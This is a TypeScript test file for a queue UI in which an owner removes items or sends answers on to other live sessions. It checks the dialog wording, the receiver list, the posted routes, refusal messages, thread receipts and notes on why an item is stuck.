  const ANSWERED = { status: "unacked", answer: { code: "R1", text: "Run it tonight.\n<b>now</b>" }, answeredAt: "2026-11-12T12:26:40.118Z", canRemove: true, canSendOn: true };
  const LIVE_ID = "7a1d5c30-94be-4f02-8c6d-3e5f7a9b1c24";
  const NEAR_ID = "2f8e6b14-5c7a-4d39-b0e1-6a4c8d2f9b57";
  const FAR_FOLDER = { cwd: "/Users/owner/Desktop/git/meadow", cwdTail: "git/meadow", profileLabel: "personal" };
  const ROWS = [
    buildSessionRow({ id: LIVE_ID, name: "meadow", ...FAR_FOLDER }),
    buildSessionRow({ id: SESSION_ID, name: "glass-atrium" }),
    buildSessionRow({ id: OTHER_RAIL_ID, name: "harbor", state: "stale" }),
    buildSessionRow({ id: ENDED_ID, name: "atrium-hooks", state: "exited", exitReason: "ended" }),
    buildSessionRow({ id: NEAR_ID, name: "quartz" }),
  ];
  const getRegion = (sessions: unknown[] | null) => ({ status: sessions === null ? "loading" : "ready", data: sessions === null ? null : { sessions, hasMore: false }, error: null, busy: false });
  const settled = () => new Promise((done) => setImmediate(done));

  // the acts as a foot wires them, over a recorded transport: `show()` renders the dialog as it stands, null once closed
  const openActs = async (item: unknown, { status = 200, body = { ok: true } as unknown, sessions = ROWS as unknown[] | null, filter = { profile: "" } } = {}) => {
    const stateful = createStatefulReact();
    const posts: Array<{ url: string; body: unknown }> = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      React: stateful.react,
      window: { UI: uiStub() },
      fetch: async (url: string, init: { body: string }) => { posts.push({ url, body: JSON.parse(init.body) }); return { status, json: async () => body }; },
    })) as ScreenModule;
    const state = { item, busy: new Map() as Busy };
    const onAct = (id: number, action: string, act: unknown) => (module.sendActionQ as (deps: unknown) => Promise<boolean>)({
      id, action, body: act, setBusy: (next: (prev: Busy) => Busy) => { state.busy = next(state.busy); }, setDrafts: () => undefined, reload: () => undefined,
    });
    type Acts = { getButtons: (item: unknown) => Array<{ label: string; onPress: () => void }>; dialog: unknown };
    const use = () => {
      stateful.resetCursor();
      return (module.useItemActsQ as (deps: unknown) => Acts)({ items: [state.item], queue: { busy: state.busy, filter, sessions: { region: getRegion(sessions) } }, onAct, focusAt: ".queue-sheet" });
    };
    const show = () => {
      const { dialog } = use();
      const tree = dialog === null ? null : (renderScreen(dialog) as RenderedNode);
      stateful.flushEffects();
      if (tree === null) return null;
      const [surface] = findNodes(tree, (node) => node.props?.atom === "DetailSurface");
      const foot = renderScreen(module.React.createElement("div", null, surface?.props.footer)) as RenderedNode;
      const press = (label: string) => (buttonLabelled(foot, label)[0]?.props.onClick as (() => void) | undefined)?.();
      const [alert] = findNodes(tree, (node) => node.props?.role === "alert");
      return { title: surface?.props.title, tree, press, buttons: findNodes(foot, (node) => node.type === "button").map(flat), alert: flat(alert as RenderedNode) };
    };
    const ask = (label: string) => {
      use().getButtons(state.item).find((button) => button.label === label)?.onPress();
      return show();
    };
    return { state, posts, show, ask, getLabels: () => getPlain(use().getButtons(state.item).map((button) => button.label)) };
  };
  const getRadios = (tree: RenderedNode) => findNodes(tree, (node) => node.type === "input" && node.props.type === "radio");
  const pick = (tree: RenderedNode, id: string) => (getRadios(tree).find((radio) => radio.props.value === id)?.props.onChange as () => void)();

  const offers = [
    { name: "both allowed", item: ANSWERED, expected: ["Remove", "Send to another session"] },
    { name: "removal alone, as on an order or an answer with no record", item: { ...ANSWERED, canSendOn: false }, expected: ["Remove"] },
    { name: "none, whatever the item's status and session say", item: { ...ANSWERED, canRemove: false, canSendOn: false }, expected: [] },
  ];
  for (const row of offers) {
    test(`the acts offered are the server's flags: ${row.name}`, async () => assert.deepEqual((await openActs(buildItem(row.item))).getLabels(), row.expected));
  }

  test("an open decision of an ended session offers Remove beside its answer; an open report keeps Mark as read as its one end", () => {
    const buttonsOf = (item: unknown) => findNodes(byClass(renderSheet({ item, queue: buildQueue().queue }), "queue-compose-buttons")[0] as RenderedNode, (node) => node.type === "button").map(nameOf);
    assert.deepEqual([buttonsOf(buildItem({ canRemove: true })), buttonsOf(buildItem({ kind: "report" }))], [["Remove", "Send answer"], ["Mark as read", "Send order"]]);
  });

  test("a recipient's acts sit under its row: Remove alone on an order, both on a report's reply, none where the server allows none", () => {
    const actsOf = (item: unknown) => {
      const tree = render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", [item])[0], onResend: () => undefined });
      return findNodes(tree, (node) => node.type === "li").map((row) => findNodes(row, (node) => node.type === "button").map(flat));
    };
    const order = { kind: "message", sendId: "s9", canRemove: true };
    assert.deepEqual(
      [actsOf(buildItem({ ...ANSWERED, ...order, canSendOn: false, canResend: true })), actsOf(buildItem({ ...ANSWERED, kind: "report" })), actsOf(buildItem({ ...ANSWERED, ...order, canRemove: false, canSendOn: false }))],
      [[["Resend"], ["Remove"]], [[], ["Remove", "Send to another session"]], [[]]],
    );
  });

  const removals = [
    { name: "an answer", item: ANSWERED, title: "Remove this item?", lead: "glass-atrium (self-named) will not get your answer." },
    { name: "a report's reply", item: { ...ANSWERED, kind: "report" }, title: "Remove this item?", lead: "glass-atrium (self-named) will not get your reply." },
    { name: "an order", item: { ...ANSWERED, kind: "message" }, title: "Remove this order?", lead: "glass-atrium (self-named) will not get this order." },
    { name: "an unanswered decision", item: { canRemove: true }, title: "Remove this item?", lead: "glass-atrium (self-named) will get no answer to it." },
  ];
  for (const row of removals) {
    test(`Remove asks first, says what the session does not get and that it cannot be undone: ${row.name}`, async () => {
      const { ask, posts } = await openActs(buildItem(row.item));
      const dialog = ask("Remove")!;
      const text = getLineText(byClass(dialog.tree, "fs-body")[0] as RenderedNode);
      assert.deepEqual([dialog.title, text.startsWith(row.lead), text.includes("This cannot be undone."), getLongSentences([text]), dialog.buttons, posts], [row.title, true, true, [], ["Cancel", "Remove"], []], text);
    });
  }

  // an unconfirmed delivery may have been read → neither dialog promises that the session never saw the words
  const readBefore = [
    { name: "removing an answer", act: "Remove", item: ANSWERED, expected: true },
    { name: "sending an answer on", act: "Send to another session", item: ANSWERED, expected: true },
    { name: "removing an unanswered decision", act: "Remove", item: { canRemove: true }, expected: false },
  ];
  for (const row of readBefore) {
    test(`the dialog says what the notice tells a session that read the words before: ${row.name}`, async () => {
      const { ask } = await openActs(buildItem(row.item));
      const text = getLineText(byClass(ask(row.act)!.tree, "fs-body").at(-1) as RenderedNode);
      assert.equal(text.includes("If it read your answer before, that notice says not to act."), row.expected, text);
    });
  }

  test("a removed secret approval's dialog says its request is dropped", async () => {
    const { ask } = await openActs(buildItem({ canRemove: true, scanApproval: { state: "pending", lineCount: 1, expiresAt: "2099-11-27T05:50:00.000Z" } }));
    assert.match(flat(ask("Remove")!.tree), /Its approval request is dropped\./);
  });

  test("a confirmed removal posts an empty body to the item's own route and closes the dialog; Cancel posts nothing", async () => {
    const { ask, show, posts } = await openActs(buildItem(ANSWERED));
    ask("Remove")!.press("Cancel");
    assert.deepEqual([show(), posts], [null, []]);
    ask("Remove")!.press("Remove");
    await settled();
    assert.deepEqual([show(), posts], [null, [{ url: "/api/queue/owner/items/41/remove", body: {} }]]);
  });

  test("the send dialog shows the question, the answer whole as plain text, its time and that it is an approval", async () => {
    const { ask } = await openActs(buildItem({ ...ANSWERED, isApprovalClass: true }));
    const dialog = ask("Send to another session")!;
    const [facts] = findNodes(dialog.tree, (node) => node.type === "dl");
    const values = findNodes(facts as RenderedNode, (node) => node.type === "dd").map(getLineText);
    assert.deepEqual([dialog.title, values], ["Send your answer to another session?", [
      "Pick the migration order", "R1 · Schema first\nRun it tonight.\n<b>now</b>", "2026-11-12 21:26 KST", "An approval decision. Your answer counts there, once.",
    ]]);
    assert.deepEqual(findNodes(facts as RenderedNode, (node) => node.props?.atom === "ProseText" || node.type === "b"), []);
  });

  test("the receivers are the other live sessions, those in the same folder first, each with its self-named mark, id, account and folder, none picked", async () => {
    const { ask } = await openActs(buildItem(ANSWERED));
    const dialog = ask("Send to another session")!;
    assert.deepEqual(byClass(dialog.tree, "queue-option").map(flat), [
      `quartz (self-named) ${NEAR_ID.slice(0, 8)} · work-dev · git/glass-atrium · Live`,
      `meadow (self-named) ${LIVE_ID.slice(0, 8)} · personal · git/meadow · Live`,
    ]);
    const sentences = byClass(dialog.tree, "fs-body").map(getLineText);
    assert.deepEqual([getRadios(dialog.tree).map((radio) => radio.props.checked), sentences.length, getLongSentences(sentences)], [[false, false], 1, []]);
  });

  // the owner picks a receiver by its name here and the act cannot be undone → read in place, before the sentence on what follows
  test("the send dialog prints once, as a plain line under the receivers, that names are unverified, with no ? in it", async () => {
    const { ask } = await openActs(buildItem(ANSWERED));
    const { tree } = ask("Send to another session")!;
    const parts = findNodes(tree, (node) => node.type === "fieldset" || node.type === "p").filter((node) => node.type === "fieldset" || byClass(node, "fs-body").length > 0 || collectText(node) === SHORT_STATEMENT);
    const [legend] = findNodes(tree, (node) => node.type === "legend");
    const concealed = ["aria-hidden", "hidden", "title", "aria-live", "role"].filter((key) => parts[1]?.props?.[key] !== undefined);
    assert.deepEqual(
      { order: parts.map((node) => (node.type === "fieldset" ? "receivers" : collectText(node) === SHORT_STATEMENT ? "names line" : "what follows")), legend: collectText(legend as RenderedNode), hints: getHints(tree), concealed },
      { order: ["receivers", "names line", "what follows"], legend: "Send it to", hints: [], concealed: [] },
    );
  });

  test("Send with no session picked posts nothing and says what is missing; with one picked it posts exactly that session", async () => {
    const { ask, show, posts } = await openActs(buildItem(ANSWERED));
    ask("Send to another session")!.press("Send");
    const unpicked = show()!;
    assert.deepEqual([posts, unpicked.alert], [[], "✕ Pick the session that gets it."]);
    pick(unpicked.tree, LIVE_ID);
    const picked = show()!;
    assert.deepEqual([getRadios(picked.tree).map((radio) => radio.props.checked), picked.alert], [[false, true], ""]);
    picked.press("Send");
    await settled();
    assert.deepEqual([show(), posts], [null, [{ url: "/api/queue/owner/items/41/send-on", body: { sessionId: LIVE_ID } }]]);
  });

  const lists = [
    { name: "no other live session", sessions: [ROWS[1], ROWS[3]], filter: { profile: "" }, expected: ["No other live session is listed."] },
    { name: "the account filter hiding the rest", sessions: [ROWS[1]], filter: { profile: "work-dev" }, expected: ["No other live session is listed.", "Only work-dev sessions are listed: the Account filter is on."] },
    { name: "the session list not read yet", sessions: null, filter: { profile: "" }, expected: ["The session list is not loaded yet."] },
  ];
  for (const row of lists) {
    test(`the receiver list says why it is short: ${row.name}`, async () => {
      const { ask } = await openActs(buildItem(ANSWERED), { sessions: row.sessions, filter: row.filter });
      const [choice] = findNodes(ask("Send to another session")!.tree, (node) => node.type === "fieldset");
      assert.deepEqual(findNodes(choice as RenderedNode, (node) => node.type === "p").map(flat), row.expected);
    });
  }

  test("a refused act keeps its dialog open with the server's reason, and an act asked anew starts with no line", async () => {
    const { ask, show } = await openActs(buildItem(ANSWERED), { status: 409, body: { error: "send_on_receiver", reason: "the receiver must be another live, listed session" } });
    pick(ask("Send to another session")!.tree, LIVE_ID);
    show()!.press("Send");
    await settled();
    const refused = show()!;
    assert.equal(refused.alert, "✕ Refused: the receiver must be another live, listed session.");
    refused.press("Cancel");
    assert.equal(ask("Remove")!.alert, "");
  });

  test("a re-read that takes the act away closes its dialog, and the act coming back does not reopen it", async () => {
    const { ask, show, state } = await openActs(buildItem(ANSWERED));
    ask("Remove");
    state.item = buildItem({ ...ANSWERED, status: "delivered", canRemove: false, canSendOn: false });
    assert.equal(show(), null);
    state.item = buildItem(ANSWERED);
    assert.equal(show(), null);
  });

  test("the list's status line names the item a taken act ended", () => {
    assert.deepEqual([call("getActionStatusQ", buildItem(ANSWERED), "remove"), call("getActionStatusQ", buildItem(ANSWERED), "send-on")], ["✓ Removed #41", "✓ #41 sent to another session"]);
  });

  const threadEnds = [
    { name: "a removed order", item: { kind: "message", sendId: "s9", withdrawReason: "owner_removed" }, expected: "Removed by you · 23:10" },
    { name: "a report's reply sent on", item: { kind: "report", withdrawReason: "owner_sent_on", sentOn: { fromId: null, toId: 52 } }, expected: "Sent to another session as #52 · 23:10" },
    { name: "a reply that came from another item", item: { kind: "report", status: "delivered", deliveredAt: "2026-11-12T13:00:00.000Z", ownerWithdrawnAt: null, sentOn: { fromId: 41, toId: null } }, expected: "✓ Received · 22:00 · sent on from #41" },
  ];
  for (const row of threadEnds) {
    test(`the Orders thread's receipt: ${row.name}`, () => {
      const item = buildItem({ answer: { code: null, text: "Ship it." }, answeredAt: ANSWERED.answeredAt, status: "withdrawn", ownerWithdrawnAt: "2026-11-12T14:10:00.000Z", ...row.item });
      const [recipient] = byClass(render("OrderEntryQ", { entry: call<unknown[]>("getThreadEntriesQ", [item])[0], onResend: () => undefined }), "queue-recipient");
      assert.equal(flat(recipient as RenderedNode).replace(/^glass-atrium /, ""), row.expected);
    });
  }

  test("a roll-up counts a removed copy as removed, never as still waiting", () => {
    const copies = ["delivered", "withdrawn", "withdrawn"].map((status, index) => buildItem({ id: 90 + index, kind: "message", status, withdrawReason: status === "withdrawn" ? "owner_removed" : null }));
    assert.deepEqual(call("getRollUpFactsQ", copies), [{ parts: ["3 sessions", "1 received", "2 removed"] }]);
  });

  const marked = { marker: { setAt: "2026-11-10T06:20:11.204Z", bgId: null } };
  const notes = [
    { name: "an ended session's open decision", item: {}, session: { exitReason: "ended" }, expected: "glass-atrium ended. Answering would start it again." },
    { name: "an ended session's open report", item: { kind: "report" }, session: { exitReason: "ended" }, expected: "glass-atrium ended. An order would start it again. Mark as read would not." },
    { name: "an ended session's permission prompt, which takes no order", item: { kind: "report", prompt: { asker: { kind: "main" }, calls: [], isConfirmed: false, confirmedAt: null } }, session: { exitReason: "ended" }, expected: "glass-atrium ended." },
    { name: "a dead session's answer", item: ANSWERED, session: { exitReason: "dead" }, expected: "glass-atrium ended: its process is gone." },
    { name: "a replaced session's answer", item: ANSWERED, session: { exitReason: "replaced" }, expected: "glass-atrium was replaced by another session." },
    { name: "an open decision whose session has an automatic resume waiting", item: {}, session: { exitReason: "ended", ...marked }, expected: "glass-atrium ended." },
    { name: "a delivery running for a live session", item: { ...ANSWERED, status: "delivering" }, session: { state: "live" }, expected: "It is being delivered now. If that fails, you can remove it." },
    { name: "a live session's open decision", item: {}, session: { state: "live" }, expected: null },
  ];
  for (const row of notes) {
    test(`why an item is stuck: ${row.name}`, () => assert.equal(call("getStuckNoteQ", buildItem({ ...row.item, session: buildSession(row.session) })), row.expected));
  }

  test("a sent-on item's sheet names the item it came from, on its way and done", () => {
    const item = buildItem({ ...ANSWERED, sentOn: { fromId: 41, toId: null }, id: 52, closedAt: ANSWERED.answeredAt });
    const LINE = "Sent on from #41, which another session posted.";
    assert.deepEqual([false, true].map((isDone) => flat(renderSheet({ item, queue: buildQueue().queue, isDone })).includes(LINE)), [true, true]);
  });
});
